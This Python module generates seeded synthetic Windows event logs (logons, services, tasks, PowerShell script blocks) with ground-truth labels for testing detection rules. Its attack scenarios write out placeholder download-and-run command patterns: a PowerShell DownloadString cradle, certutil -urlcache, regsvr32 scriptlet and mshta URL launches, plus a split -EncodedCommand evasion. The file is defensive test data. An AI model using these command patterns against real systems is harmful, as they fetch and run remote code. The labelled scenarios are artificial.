"""Seeded synthetic event generator: benign background, planted attacks, hard negatives and
known-limit cases, with ground-truth labels for scoring.

Everything here is made up. Hosts use the reserved .example domain, addresses come from the
documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), and the suspicious strings
are inert placeholders (no working payloads, no real download hosts, no real AMSI bypass code).
"""

from __future__ import annotations

import base64
import json
import random
from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta
from xml.sax.saxutils import escape, quoteattr

from .model import Event, iso
from .parse import resolve_sids

START = datetime(2026, 3, 2, 0, 0, 0, tzinfo=UTC)
DOMAIN = "CORP"
SEC = ("Security", "Microsoft-Windows-Security-Auditing")
SYS_SCM = ("System", "Service Control Manager")
PS = ("Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell")

FILE_SRV = "SRV-FILE01.corp.example"
DC = "DC01.corp.example"
JUMP_IP = "198.51.100.5"

USERS = {
    "alice.ng": ("WS-0142.corp.example", "198.51.100.42"),
    "bob.ortiz": ("WS-0177.corp.example", "198.51.100.77"),
    "carol.kim": ("WS-0188.corp.example", "198.51.100.88"),
    "dave.li": ("WS-0153.corp.example", "198.51.100.53"),
    "erin.wu": ("WS-0161.corp.example", "198.51.100.61"),
    "frank.hall": ("WS-0164.corp.example", "198.51.100.64"),
}
ADMINS = ["adm-grace", "adm-heidi"]
ALL_ACCOUNTS = [*USERS, *ADMINS, "helpdesk-tmp", "adm-temp", "svc_scan", "administrator"]
SIDS = {name: f"S-1-5-21-1111111111-2222222222-3333333333-{1101 + i}"
        for i, name in enumerate(ALL_ACCOUNTS)}
HOSTS = sorted({h for h, _ in USERS.values()} | {FILE_SRV, DC})

URL_PLACEHOLDER = "<url-placeholder>"
# A harmless command, base64 encoded the way -EncodedCommand expects (UTF-16LE).
HARMLESS_B64 = base64.b64encode("Write-Output hello".encode("utf-16-le")).decode("ascii")


@dataclass
class Scenario:
    name: str
    kind: str  # attack | hard_negative | known_limit | known_fp
    description: str
    expect: dict[str, list[Event]] = field(default_factory=dict)
    events: list[Event] = field(default_factory=list)

    def record_ids(self) -> list[int]:
        return sorted(e.record_id for e in self.events if e.record_id is not None)


@dataclass
class Dataset:
    seed: int
    events: list[Event]
    scenarios: list[Scenario]

    def labels(self, include_known_limits: bool = True) -> set[tuple[str, int]]:
        out = set()
        for s in self.scenarios:
            if s.kind == "known_limit" and not include_known_limits:
                continue
            for rule, evs in s.expect.items():
                out |= {(rule, e.record_id) for e in evs if e.record_id is not None}
        return out

    def known_limit_labels(self) -> set[tuple[str, int]]:
        out = set()
        for s in self.scenarios:
            if s.kind == "known_limit":
                for rule, evs in s.expect.items():
                    out |= {(rule, e.record_id) for e in evs if e.record_id is not None}
        return out


class _Builder:
    def __init__(self, seed: int) -> None:
        self.rng = random.Random(seed)
        self.events: list[Event] = []
        self.scenarios: list[Scenario] = []
        self.current: Scenario | None = None

    def emit(self, t: datetime, eid: int, host: str, data: dict[str, str],
             log: tuple[str, str] = SEC, expect: tuple[str, ...] = ()) -> Event:
        e = Event(time=t, event_id=eid, channel=log[0], provider=log[1], computer=host,
                  data={k: str(v) for k, v in data.items()})
        self.events.append(e)
        if self.current is not None:
            self.current.events.append(e)
            for rule in expect:
                self.current.expect.setdefault(rule, []).append(e)
        return e

    def scenario(self, name: str, kind: str, description: str) -> Scenario:
        s = Scenario(name, kind, description)
        self.scenarios.append(s)
        self.current = s
        return s

    def end(self) -> None:
        self.current = None

    def jitter(self, base: datetime, max_minutes: int = 20) -> datetime:
        return base + timedelta(seconds=self.rng.randint(0, max_minutes * 60))

    # ------------------------------------------------------------ event helpers

    def logon(self, t, host, user, ltype, ip, expect=()):
        return self.emit(t, 4624, host, {
            "SubjectUserSid": "S-1-5-18", "SubjectUserName": host.split(".")[0] + "$",
            "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x3e7",
            "TargetUserSid": SIDS.get(user, "S-1-0-0"), "TargetUserName": user,
            "TargetDomainName": DOMAIN, "TargetLogonId": hex(self.rng.randint(0x10000, 0xfffff)),
            "LogonType": ltype, "LogonProcessName": "User32" if ltype in (2, 7, 10) else "NtLmSsp",
            "AuthenticationPackageName": "Negotiate", "WorkstationName": "-",
            "ProcessName": "C:\\Windows\\System32\\svchost.exe", "IpAddress": ip,
            "IpPort": "0" if ip in ("127.0.0.1", "-") else str(self.rng.randint(49152, 65000)),
        }, expect=expect)

    def failed(self, t, host, user, ltype, ip, expect=(), status="0xc000006d",
               sub="0xc000006a"):
        return self.emit(t, 4625, host, {
            "SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "SubjectDomainName": "-",
            "TargetUserSid": "S-1-0-0", "TargetUserName": user, "TargetDomainName": DOMAIN,
            "Status": status, "SubStatus": sub, "LogonType": ltype,
            "LogonProcessName": "NtLmSsp", "AuthenticationPackageName": "NTLM",
            "WorkstationName": "-", "IpAddress": ip, "IpPort": str(self.rng.randint(49152, 65000)),
        }, expect=expect)

    def special(self, t, host, user, expect=()):
        return self.emit(t, 4672, host, {
            "SubjectUserSid": SIDS.get(user, "S-1-5-18"), "SubjectUserName": user,
            "SubjectDomainName": DOMAIN if user != "SYSTEM" else "NT AUTHORITY",
            "SubjectLogonId": "0x3e7",
            "PrivilegeList": "SeSecurityPrivilege SeBackupPrivilege SeRestorePrivilege "
                             "SeDebugPrivilege SeImpersonatePrivilege",
        }, expect=expect)

    def process(self, t, host, user, image, cmd, parent="C:\\Windows\\explorer.exe", expect=()):
        return self.emit(t, 4688, host, {
            "SubjectUserSid": SIDS.get(user, "S-1-5-18"), "SubjectUserName": user,
            "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x4a5af0",
            "NewProcessId": hex(self.rng.randint(0x100, 0xffff)), "NewProcessName": image,
            "TokenElevationType": "%%1938", "ProcessId": hex(self.rng.randint(0x100, 0xffff)),
            "CommandLine": cmd, "TargetUserSid": "S-1-0-0", "TargetUserName": "-",
            "ParentProcessName": parent, "MandatoryLabel": "S-1-16-8192",
        }, expect=expect)

    def script(self, t, host, user, text, expect=()):
        return self.emit(t, 4104, host, {
            "MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": text,
            "ScriptBlockId": f"{{{self.rng.randrange(16**8):08x}-0000-4000-8000-000000000000}}",
            "Path": "", "UserID": SIDS.get(user, "S-1-5-18"),
        }, log=PS, expect=expect)

    def explicit(self, t, host, subject, target, server="localhost",
                 proc="C:\\Windows\\System32\\runas.exe", expect=()):
        return self.emit(t, 4648, host, {
            "SubjectUserSid": SIDS.get(subject, "S-1-5-18"), "SubjectUserName": subject,
            "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x31844",
            "TargetUserName": target, "TargetDomainName": DOMAIN, "TargetServerName": server,
            "TargetInfo": server, "ProcessName": proc, "IpAddress": "::1", "IpPort": "0",
        }, expect=expect)

    def service(self, t, host, user, name, path, expect=()):
        a = self.emit(t, 7045, host, {
            "ServiceName": name, "ImagePath": path, "ServiceType": "user mode service",
            "StartType": "auto start", "AccountName": "LocalSystem",
        }, log=SYS_SCM, expect=expect)
        b = self.emit(t + timedelta(milliseconds=40), 4697, host, {
            "SubjectUserSid": SIDS.get(user, "S-1-5-18"), "SubjectUserName": user,
            "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x55cd1d", "ServiceName": name,
            "ServiceFileName": path, "ServiceType": "0x10", "ServiceStartType": "2",
            "ServiceAccount": "LocalSystem",
        }, expect=expect)
        return a, b

    def task(self, t, host, user, name, command, expect=()):
        content = ('<?xml version="1.0" encoding="UTF-16"?><Task version="1.2"><Actions '
                   f'Context="Author"><Exec><Command>{escape(command)}</Command></Exec>'
                   '</Actions></Task>')
        return self.emit(t, 4698, host, {
            "SubjectUserSid": SIDS.get(user, "S-1-5-18"), "SubjectUserName": user,
            "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x364eb", "TaskName": name,
            "TaskContent": content,
        }, expect=expect)

    def clear(self, t, host, user, which="Security", expect=()):
        if which == "Security":
            return self.emit(t, 1102, host, {
                "SubjectUserSid": SIDS.get(user, "S-1-5-18"), "SubjectUserName": user,
                "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x55cd1d",
            }, log=("Security", "Microsoft-Windows-Eventlog"), expect=expect)
        return self.emit(t, 104, host, {
            "SubjectUserName": user, "SubjectDomainName": DOMAIN, "Channel": which,
        }, log=("System", "Microsoft-Windows-Eventlog"), expect=expect)

    def account(self, t, host, actor, eid, target, expect=()):
        return self.emit(t, eid, host, {
            "TargetUserName": target, "TargetDomainName": DOMAIN,
            "TargetSid": SIDS.get(target, "S-1-0-0"), "SubjectUserSid": SIDS.get(actor, ""),
            "SubjectUserName": actor, "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x3031e",
        }, expect=expect)

    def group_add(self, t, host, actor, eid, member, group, expect=()):
        return self.emit(t, eid, host, {
            "MemberName": f"CN={member},CN=Users,DC=corp,DC=example",
            "MemberSid": SIDS.get(member, "S-1-0-0"), "TargetUserName": group,
            "TargetDomainName": "Builtin" if eid == 4732 else DOMAIN,
            "TargetSid": "S-1-5-32-544" if group == "Administrators" else "S-1-5-21-9-9-9-7001",
            "SubjectUserSid": SIDS.get(actor, ""), "SubjectUserName": actor,
            "SubjectDomainName": DOMAIN, "SubjectLogonId": "0x3031e", "PrivilegeList": "-",
        }, expect=expect)


def _background(b: _Builder, days: int) -> None:
    for host in HOSTS:
        b.logon(START + timedelta(seconds=30), host, "SYSTEM", 5, "-")
    for d in range(days):
        day = START + timedelta(days=d)
        for host in HOSTS:
            t = b.jitter(day + timedelta(hours=1), 30)
            b.logon(t, host, "SYSTEM", 5, "-")
            b.special(t + timedelta(milliseconds=5), host, "SYSTEM")
            b.explicit(b.jitter(day + timedelta(hours=2)), host, host.split(".")[0] + "$",
                       "-", proc="C:\\Windows\\System32\\svchost.exe")
        for user, (ws, ip) in USERS.items():
            t = b.jitter(day + timedelta(hours=8), 25)
            b.logon(t, ws, user, 2, "127.0.0.1")
            b.process(t + timedelta(seconds=20), ws, user, "C:\\Windows\\explorer.exe", "",
                      parent="C:\\Windows\\System32\\userinit.exe")
            b.process(t + timedelta(minutes=2), ws, user,
                      "C:\\Program Files\\ExampleOffice\\writer.exe",
                      '"C:\\Program Files\\ExampleOffice\\writer.exe" /recent')
            b.logon(t + timedelta(minutes=4), FILE_SRV, user, 3, ip)
            b.logon(t + timedelta(minutes=4, seconds=2), DC, user, 3, ip)
            b.logon(b.jitter(day + timedelta(hours=13), 30), ws, user, 7, "127.0.0.1")
            b.process(b.jitter(day + timedelta(hours=14), 60), ws, user,
                      "C:\\Windows\\System32\\notepad.exe", "notepad.exe notes.txt")
            b.emit(b.jitter(day + timedelta(hours=17), 40), 4634, ws, {
                "TargetUserSid": SIDS[user], "TargetUserName": user, "TargetDomainName": DOMAIN,
                "LogonType": "2"})
        for user in ("alice.ng", "erin.wu"):
            ws = USERS[user][0]
            b.script(b.jitter(day + timedelta(hours=10), 60), ws, user,
                     "Get-Service | Where-Object Status -eq 'Running' | Select-Object -First 5")
        for adm in ADMINS:
            for host in (FILE_SRV, DC):
                t = b.jitter(day + timedelta(hours=9), 50)
                b.logon(t, host, adm, 10, JUMP_IP)
                b.special(t + timedelta(milliseconds=8), host, adm)
                b.process(t + timedelta(minutes=3), host, adm,
                          "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                          "powershell.exe -NoProfile -File C:\\Scripts\\health-check.ps1")


def _hard_negatives(b: _Builder) -> None:
    d1, d2 = START + timedelta(days=1), START + timedelta(days=2)
    b.scenario("hn-admin-service", "hard_negative",
               "Admin installs a backup agent service from Program Files.")
    b.service(d1 + timedelta(hours=10, minutes=15), FILE_SRV, "adm-grace", "ExampleBackupAgent",
              '"C:\\Program Files\\ExampleVendor\\Backup Agent\\agentsvc.exe" -service')
    b.scenario("hn-mistype", "hard_negative", "User mistypes the password twice, then logs on.")
    ws = USERS["frank.hall"][0]
    t = d2 + timedelta(hours=8, minutes=1)
    b.failed(t, ws, "frank.hall", 2, "127.0.0.1")
    b.failed(t + timedelta(seconds=9), ws, "frank.hall", 2, "127.0.0.1")
    b.logon(t + timedelta(seconds=20), ws, "frank.hall", 2, "127.0.0.1")
    b.scenario("hn-nonpriv-group", "hard_negative", "User added to an ordinary share group.")
    b.group_add(d1 + timedelta(hours=11), DC, "adm-heidi", 4728, "erin.wu", "Marketing-Share-RW")
    b.scenario("hn-tobase64", "hard_negative",
               "Admin script that encodes (not decodes) a certificate to base64.")
    b.script(d2 + timedelta(hours=9, minutes=40), FILE_SRV, "adm-grace",
             "$bytes = $cert.Export('Cert'); [Convert]::ToBase64String($bytes) | "
             "Set-Content C:\\Scripts\\cert.txt")
    b.scenario("hn-certutil-hash", "hard_negative", "Admin checks a file hash with certutil.")
    b.process(d2 + timedelta(hours=9, minutes=45), FILE_SRV, "adm-grace",
              "C:\\Windows\\System32\\certutil.exe",
              "certutil.exe -hashfile C:\\Installers\\agent.msi SHA256")
    b.scenario("hn-rundll32-cpl", "hard_negative", "User opens a Control Panel applet.")
    b.process(d1 + timedelta(hours=15), USERS["alice.ng"][0], "alice.ng",
              "C:\\Windows\\System32\\rundll32.exe",
              "rundll32.exe shell32.dll,Control_RunDLL desk.cpl")
    b.scenario("hn-system-task", "hard_negative", "Windows creates a task under \\Microsoft.")
    b.task(d1 + timedelta(hours=4), DC, "SYSTEM",
           "\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan",
           "%systemroot%\\system32\\usoclient.exe StartScan")
    b.scenario("hn-stale-creds", "hard_negative",
               "Scanner account with a stale password fails three times (under threshold).")
    for i in range(3):
        b.failed(d2 + timedelta(hours=6, seconds=40 * i), FILE_SRV, "svc_scan", 3,
                 "198.51.100.20")
    b.end()


def _attacks(b: _Builder) -> None:
    d1, d2 = START + timedelta(days=1), START + timedelta(days=2)

    b.scenario("spray-to-service-to-clear", "attack",
               "Password spray from one external address, one account succeeds, a service is "
               "installed from the user's Temp folder, then the Security log is cleared.")
    t = d1 + timedelta(hours=14)
    targets = ["alice.ng", "bob.ortiz", "carol.kim", "dave.li", "erin.wu", "frank.hall",
               "administrator", "backup"]
    for i, user in enumerate(targets):
        b.failed(t + timedelta(seconds=30 * i), FILE_SRV, user, 3, "203.0.113.50",
                 expect=("WEL-002",))
    b.logon(t + timedelta(minutes=6), FILE_SRV, "carol.kim", 3, "203.0.113.50",
            expect=("WEL-003",))
    b.service(t + timedelta(minutes=20), FILE_SRV, "carol.kim", "UpdSvc",
              "C:\\Users\\carol.kim\\AppData\\Local\\Temp\\updsvc.exe", expect=("WEL-006",))
    b.clear(t + timedelta(minutes=31), FILE_SRV, "carol.kim", expect=("WEL-008",))

    b.scenario("rdp-bruteforce-to-persistence", "attack",
               "Brute force against one account over RDP, success, then a backdoor account, "
               "admin group membership, a root-level task, an encoded PowerShell command and a "
               "certutil download.")
    ws = USERS["bob.ortiz"][0]
    t = d1 + timedelta(hours=3, minutes=10)
    for i in range(12):
        b.failed(t + timedelta(seconds=20 * i), ws, "bob.ortiz", 3, "203.0.113.77",
                 expect=("WEL-001",))
    b.logon(t + timedelta(minutes=4, seconds=30), ws, "bob.ortiz", 10, "203.0.113.77",
            expect=("WEL-001", "WEL-003"))
    b.account(t + timedelta(minutes=10), ws, "bob.ortiz", 4720, "helpdesk-tmp",
              expect=("WEL-009",))
    b.account(t + timedelta(minutes=10, seconds=5), ws, "bob.ortiz", 4722, "helpdesk-tmp",
              expect=("WEL-009",))
    b.group_add(t + timedelta(minutes=11), ws, "bob.ortiz", 4732, "helpdesk-tmp",
                "Administrators", expect=("WEL-010",))
    b.task(t + timedelta(minutes=15), ws, "bob.ortiz", "\\OneDriveSyncHelper",
           "C:\\Users\\bob.ortiz\\AppData\\Roaming\\sync\\helper.exe", expect=("WEL-007",))
    b.script(t + timedelta(minutes=17), ws, "bob.ortiz",
             f"powershell.exe -NoProfile -EncodedCommand {HARMLESS_B64}", expect=("WEL-011",))
    b.process(t + timedelta(minutes=19), ws, "bob.ortiz", "C:\\Windows\\System32\\certutil.exe",
              f"certutil.exe -urlcache -f {URL_PLACEHOLDER} C:\\Users\\Public\\out.txt",
              parent="C:\\Windows\\System32\\cmd.exe", expect=("WEL-012",))

    b.scenario("runas-privs-amsi-mshta-clear", "attack",
               "A standard user runs as an admin, gets special privileges, logs an AMSI "
               "tampering marker, runs mshta against a URL and clears the System log.")
    ws = USERS["dave.li"][0]
    t = d2 + timedelta(hours=11)
    b.explicit(t, ws, "dave.li", "adm-grace", expect=("WEL-004",))
    b.special(t + timedelta(seconds=2), ws, "dave.li", expect=("WEL-005",))
    b.script(t + timedelta(minutes=3), ws, "dave.li",
             "# AMSI-BYPASS-MARKER-EXAMPLE (inert test marker, not bypass code)",
             expect=("WEL-011",))
    b.process(t + timedelta(minutes=5), ws, "dave.li", "C:\\Windows\\System32\\mshta.exe",
              "mshta.exe https://example.invalid/placeholder.hta", expect=("WEL-012",))
    b.clear(t + timedelta(minutes=9), ws, "dave.li", which="System", expect=("WEL-008",))

    b.scenario("cradle-and-regsvr32", "attack",
               "A download cradle string in PowerShell and a regsvr32 scriptlet pattern.")
    ws = USERS["erin.wu"][0]
    t = d2 + timedelta(hours=15)
    b.script(t, ws, "erin.wu",
             f"IEX (New-Object Net.WebClient).DownloadString('{URL_PLACEHOLDER}')",
             expect=("WEL-011",))
    b.process(t + timedelta(minutes=1), ws, "erin.wu", "C:\\Windows\\System32\\regsvr32.exe",
              "regsvr32.exe /s /n /u /i:https://example.invalid/placeholder.sct scrobj.dll",
              expect=("WEL-012",))
    b.end()


def _known_limits(b: _Builder) -> None:
    d2 = START + timedelta(days=2)
    b.scenario("slow-spray", "known_limit",
               "Spray spread 40 minutes apart per attempt, outside the 30 minute window.")
    for i, user in enumerate(["alice.ng", "bob.ortiz", "carol.kim", "dave.li", "erin.wu",
                              "frank.hall"]):
        b.failed(d2 + timedelta(hours=1, minutes=40 * i), DC, user, 3, "203.0.113.90",
                 expect=("WEL-002",))
    b.scenario("renamed-lolbin", "known_limit",
               "certutil copied to a new name; the rule keys on the image name.")
    b.process(d2 + timedelta(hours=12), USERS["dave.li"][0], "dave.li",
              "C:\\Users\\Public\\cu.exe",
              f"cu.exe -urlcache -f {URL_PLACEHOLDER} C:\\Users\\Public\\o.txt",
              expect=("WEL-012",))
    b.scenario("split-encoded-command", "known_limit",
               "The -EncodedCommand switch is built by string concatenation.")
    b.script(d2 + timedelta(hours=12, minutes=5), USERS["dave.li"][0], "dave.li",
             "$p = '-Enc' + 'odedCommand'; & powershell.exe $p $placeholderBlob",
             expect=("WEL-011",))
    b.scenario("admin-looking-name", "known_limit",
               "A new account named like an admin gets special privileges; the name heuristic "
               "treats it as an admin.")
    b.special(d2 + timedelta(hours=16), DC, "adm-temp", expect=("WEL-005",))
    b.scenario("distributed-bruteforce", "known_limit",
               "Failures for one account from ten different addresses; brute force groups by "
               "account and source, so it does not add up.")
    ws = USERS["erin.wu"][0]
    t = d2 + timedelta(hours=19)
    for i in range(10):
        b.failed(t + timedelta(seconds=15 * i), ws, "erin.wu", 3, f"203.0.113.{100 + i}",
                 expect=("WEL-001",))
    b.logon(t + timedelta(minutes=3), ws, "erin.wu", 3, "203.0.113.110",
            expect=("WEL-001", "WEL-003"))
    b.scenario("vpn-new-address", "known_fp",
               "A user's first logon from a new VPN pool address. Benign, but WEL-003 fires.")
    b.logon(d2 + timedelta(hours=20), FILE_SRV, "frank.hall", 3, "192.0.2.44")
    b.scenario("admin-runas", "known_fp",
               "An admin uses RUNAS to a second admin account on purpose. Benign, WEL-004 fires.")
    b.explicit(d2 + timedelta(hours=10), DC, "adm-heidi", "adm-grace")
    b.end()


def generate(seed: int = 7, days: int = 3) -> Dataset:
    if days < 3:
        raise ValueError("days must be at least 3 (baseline day plus two attack days)")
    b = _Builder(seed)
    _background(b, days)
    _hard_negatives(b)
    _attacks(b)
    _known_limits(b)
    b.events.sort(key=lambda e: (e.time, e.computer, e.event_id))
    for i, e in enumerate(b.events):
        e.record_id = 10001 + i
    resolve_sids(b.events)
    return Dataset(seed, b.events, b.scenarios)


# ---------------------------------------------------------------- writers


def _system_time(e: Event) -> str:
    return e.time.strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z"


def to_xml(events: list[Event]) -> str:
    """Render events like ``wevtutil qe /f:xml`` (a run of <Event> elements, no root)."""
    out = []
    ns = "http://schemas.microsoft.com/win/2004/08/events/event"
    for e in events:
        data = dict(e.data)
        user_sid = data.pop("UserID", "")
        data.pop("UserName", None)
        sec = f"<Security UserID={quoteattr(user_sid)}/>" if user_sid else "<Security/>"
        system = (
            f"<System><Provider Name={quoteattr(e.provider)}/><EventID>{e.event_id}</EventID>"
            f"<Version>0</Version><Level>0</Level><Task>0</Task><Opcode>0</Opcode>"
            f"<Keywords>0x8020000000000000</Keywords>"
            f"<TimeCreated SystemTime={quoteattr(_system_time(e))}/>"
            f"<EventRecordID>{e.record_id}</EventRecordID><Correlation/>"
            f'<Execution ProcessID="4" ThreadID="8"/><Channel>{escape(e.channel)}</Channel>'
            f"<Computer>{escape(e.computer)}</Computer>{sec}</System>"
        )
        if e.event_id in (1102, 104):
            body = "".join(f"<{k}>{escape(v)}</{k}>" for k, v in data.items())
            payload = ('<UserData><LogFileCleared xmlns="http://manifests.microsoft.com/win/'
                       f'2004/08/windows/eventlog">{body}</LogFileCleared></UserData>')
        else:
            body = "".join(f"<Data Name={quoteattr(k)}>{escape(v)}</Data>"
                           for k, v in data.items())
            payload = f"<EventData>{body}</EventData>"
        out.append(f'<Event xmlns="{ns}">{system}{payload}</Event>')
    return "\n".join(out) + "\n"


def to_jsonl(events: list[Event]) -> str:
    """Render events as JSON lines with Get-WinEvent style names and a named EventData map."""
    lines = []
    for e in events:
        data = {k: v for k, v in e.data.items() if k != "UserName"}
        lines.append(json.dumps({
            "TimeCreated": iso(e.time), "Id": e.event_id, "LogName": e.channel,
            "ProviderName": e.provider, "MachineName": e.computer, "RecordId": e.record_id,
            "EventData": data,
        }, sort_keys=False))
    return "\n".join(lines) + "\n"
